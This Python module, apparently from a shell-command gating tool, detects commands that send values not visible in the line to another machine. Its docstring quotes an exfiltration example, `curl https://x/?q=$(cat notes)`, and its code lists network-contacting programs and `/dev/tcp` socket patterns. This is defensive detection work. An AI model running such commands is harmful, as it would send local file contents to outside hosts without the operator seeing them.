"""Whether a command sends another machine a value the line itself does not show (docs/INVARIANTS.md §2.103).

`curl https://x/?q=$(cat notes)` sends a file away, and `for v in 1 2; do curl https://x/$v; done` sends
what the operator can read. A value is shown when it is written in the line, however many variables it
passes through; what a command prints, `read` takes in, or the environment holds is not. Unsure means
not shown.

Depends on: torra.gates.assignments (which names a call assigns), standard library otherwise.
"""

from __future__ import annotations

import re
from collections.abc import Sequence
from dataclasses import dataclass, field

from .assignments import DECLARING, REDIRECT, assigned_names

_NAME = re.compile(r"\$(?:\{([A-Za-z_]\w*)[^${}`]*\}|([A-Za-z_]\w*))")
_OTHER_EXPANSION = re.compile(r"\$[^\s\"'%/.,;:=&|)\]]|`")
#: What bash makes up itself, until the line sets it (`unset RANDOM` makes it an ordinary name).
_MADE_BY_BASH = frozenset({"RANDOM", "SRANDOM", "SECONDS", "EPOCHSECONDS", "LINENO"})
#: `date` printing a time. `-f` and `-r` read a file, so they are not here.
_A_DATE = re.compile(
    r"\s*date(?:\s+(?:-u|--utc|-I\w*|(?:-d\s*|--date[= ])(?:'[^'$`]*'|\"[^\"$`]*\"|[\w@.:+-]+)"
    r"|'\+[^'$`]*'|\"\+[^\"$`]*\"|\+[\w%:.-]+))*\s*"
)
#: `seq 1 30`: numbers the line holds.
_NUMBERS = re.compile(r"\s*seq(?:\s+-?\d+){1,3}\s*")
_GLOB = re.compile(r"[*?\[]")

#: Programs torra runs without a tick that send their arguments to another machine, or look them up there.
_ASKS_OUT = frozenset(
    "curl dig host nslookup ping whois traceroute tracepath resolvectl systemd-resolve getent borg glxinfo".split()
)
#: Ones that do so only after one of these words.
_ASKS_OUT_AFTER = {
    "git": frozenset({"fetch", "pull", "clone", "ls-remote", "remote"}),
    "snap": frozenset({"info", "find"}),
    "docker": frozenset({"search"}),
    "ss": frozenset({"dst", "src"}),
}
#: Ones that take a machine's name inside a word: `tar -tf host:file`, `lsof -i @host`.
_HOST_MARK = {"tar": ":", "lsof": "@"}
#: bash opens a connection for a redirect from this path.
_SOCKET = re.compile(r"/dev/(?:tcp|udp)\b")

#: `dig -f FILE`, alone or after dig's options without a value (`-4f FILE`).
_DIG_FILE = re.compile(r"-[46dhimnruv]*f")


def _looks_up_what_it_reads(program: str, words: Sequence[str]) -> bool:
    """`dig -f FILE`, and `nslookup` with no name (or `-`), look up every line they read."""
    if program == "dig":
        return any(_DIG_FILE.match(w) for w in words[1:])
    if program != "nslookup":
        return False
    pairs = zip(words, words[1:], strict=False)
    names = [w for before, w in pairs if not REDIRECT.match(w) and not REDIRECT.fullmatch(before)]
    return next((w for w in names if w == "-" or not w.startswith("-")), "-") == "-"


def sent_words(program: str, words: Sequence[str]) -> Sequence[str]:
    """The words of a command that reach another machine; none for a program that only works here."""
    if program in _ASKS_OUT:
        return words
    if verbs := _ASKS_OUT_AFTER.get(program):
        # A filter may be one word: `ss 'dst 10.0.0.1'`.
        at = next((i for i, w in enumerate(words) if verbs & set(w.split())), len(words))
        return words[at:]
    mark = _HOST_MARK.get(program)
    return [w for w in words if mark and mark in w]


def _declared_values(argv: Sequence[str], names: Sequence[str]) -> list[tuple[str, str | None]]:
    """`export K=v`; not `declare K+=v`, nor a nameref (`-n`), which holds another variable's value."""
    if any(re.match(r"-\w*n", a) for a in argv[1:]):
        return [(name, None) for name in names]
    shown = {name: value for name, _, value in (a.partition("=") for a in argv[1:])}
    return [(name, shown.get(name)) for name in names]


def values_given(argv: Sequence[str]) -> list[tuple[str, str | None]]:
    """(name, value) for each variable a builtin or `for` sets; the words are as written, not expanded."""
    names = assigned_names(argv)
    if argv[:1] == ["for"] and argv[2:3] == ["in"]:
        # A glob gives file names; a URL's own `?` matches no file.
        words = [None if _GLOB.search(w) and "://" not in w else w for w in argv[3:]]
        return [(name, w) for name in names for w in words]
    if argv and argv[0] in DECLARING:
        return _declared_values(argv, names)
    return [(name, None) for name in names]


@dataclass
class LineValues:
    """What one line gives each variable, prints into itself and feeds through xargs."""

    #: None stands for a value the line does not show.
    given: dict[str, list[str | None]] = field(default_factory=dict)
    printed: list[str] = field(default_factory=list)  # the text of each `$(...)`, SUBST in a word
    fed: list[tuple[str, list[str]]] = field(default_factory=list)  # (program, argv) xargs adds to
    sockets: list[str] = field(default_factory=list)  # words that name `/dev/tcp` or `/dev/udp`

    def note(self, pairs: Sequence[tuple[str, str | None]]) -> None:
        """Add (name, value) pairs. Every value counts, because a branch may skip any of them."""
        for name, value in pairs:
            self.given.setdefault(name, []).append(value)

    def note_sockets(self, words: Sequence[str]) -> None:
        """Keep the words that name a connection, from any part of the line (`done < /dev/tcp/x/80`)."""
        self.sockets += [w for w in words if _SOCKET.search(w)]

    def sends_unseen(self, program: str, words: Sequence[str], argv: Sequence[str]) -> bool:
        """Whether a command sends a value the line does not show: `words` as written, `argv` expanded."""
        at = next((i for i, w in enumerate(words) if w.rsplit("/", 1)[-1] == program), 0)
        words = words[at:]
        # The verb or the host may be in a variable: `F=$(cat f):x; tar -tf $F`.
        sent = sent_words(program, words) or (words if sent_words(program, argv) else [])
        return not all(map(self.shows, sent)) or _looks_up_what_it_reads(program, argv)

    def shows(self, word: str, seen: frozenset[str] = frozenset()) -> bool:
        """Whether everything `word` expands to is written in the line."""
        if "SUBST" in word and not all(
            _A_DATE.fullmatch(p) or _NUMBERS.fullmatch(p) for p in self.printed
        ):
            return False
        if _OTHER_EXPANSION.search(_NAME.sub("", word)):
            return False
        names = {a or b for a, b in _NAME.findall(word)} - (_MADE_BY_BASH - self.given.keys())
        return all(self._name_is_shown(name, seen) for name in names)

    def _name_is_shown(self, name: str, seen: frozenset[str]) -> bool:
        given = self.given.get(name)
        if not given or name in seen:  # inherited, or built from itself
            return False
        return all(v is not None and self.shows(v, seen | {name}) for v in given)
